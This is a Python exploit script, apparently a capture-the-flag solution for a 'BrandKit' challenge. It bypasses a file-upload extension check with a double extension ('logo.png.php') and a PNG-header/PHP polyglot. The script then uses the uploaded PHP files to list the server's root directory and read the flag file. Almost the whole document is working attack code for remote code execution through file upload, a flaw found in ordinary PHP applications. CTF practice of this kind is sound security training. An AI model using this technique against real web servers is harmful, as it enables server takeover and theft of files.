#!/usr/bin/env python3
"""BrandKit exploit: PNG magic prefix + PHP body, double extension logo.png.php.

Vulnerability: the upload extension check looks at the 2nd dot-separated segment
(so `logo.png.php` -> ext = `png` passes), but the stored filename keeps `.php`,
which nginx routes to PHP-FPM.  finfo only checks the leading magic bytes, so a
PNG-header + PHP-code polyglot passes the content check.
"""
import re, sys, urllib.request, http.cookiejar, urllib.error

BASE = "http://q9ku7eef.chals.mctf.io"
PNG = b"\x89PNG\r\n\x1a\n"

LIST_ROOT = b"""<?php
header('Content-Type: text/plain');
foreach (glob('/*') as $p) { echo $p, "\\n"; }
?>"""

def php_readfile(path):
    q = "'" + path.replace("\\", "\\\\").replace("'", "\\'") + "'"
    return ("<?php\nheader('Content-Type: text/plain');\nreadfile(%s);\n?>" % q).encode()

def multipart(filename, body, boundary):
    crlf = b"\r\n"
    disp = ('Content-Disposition: form-data; name="logo"; filename="%s"' % filename).encode()
    return b"".join([
        b"--" + boundary + crlf,
        disp + crlf,
        b"Content-Type: image/png" + crlf,
        crlf,
        body,
        crlf + b"--" + boundary + b"--" + crlf,
    ])

def post_logo(opener, filename, body):
    boundary = b"----brandkitboundary01"
    req = urllib.request.Request(BASE + "/upload.php",
        data=multipart(filename, body, boundary), method="POST",
        headers={"Content-Type": "multipart/form-data; boundary=----brandkitboundary01"})
    try:
        with opener.open(req, timeout=60) as r:
            r.read()
    except urllib.error.HTTPError:
        pass
    with opener.open(BASE + "/", timeout=30) as r:
        html = r.read().decode("utf-8", "replace")
    m = re.search(r'src="(/uploads/[^"]+)"', html)
    return m.group(1) if m else None

def strip_png(raw):
    return raw[len(PNG):] if raw.startswith(PNG) else raw

def main():
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    opener.open(BASE + "/", timeout=30)

    rel = post_logo(opener, "logo.png.php", PNG + LIST_ROOT)
    print("[*] stored:", rel)
    with opener.open(BASE + rel, timeout=30) as r:
        text = strip_png(r.read()).decode("utf-8", "replace")
    lines = [l.strip() for l in text.splitlines() if l.strip()]
    flag_path = next((l for l in lines if re.search(r"flag", l, re.I)), None)
    if not flag_path:
        print("[-] flag path not found. listing:")
        print("\n".join(lines))
        return 1
    print("[*] flag path:", flag_path)

    # fresh session + unique name to avoid any overwrite ambiguity
    jar2 = http.cookiejar.CookieJar()
    opener2 = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar2))
    opener2.open(BASE + "/", timeout=30)
    rel2 = post_logo(opener2, "read.png.php", PNG + php_readfile(flag_path))
    with opener2.open(BASE + rel2, timeout=30) as r:
        raw = strip_png(r.read())
    m = re.search(rb"MetaCTF\{[^}]+\}", raw)
    if m:
        print("[+] FLAG:", m.group(0).decode())
    else:
        print("[*] raw:", raw[-500:].decode("utf-8", "replace"))

if __name__ == "__main__":
    sys.exit(main())
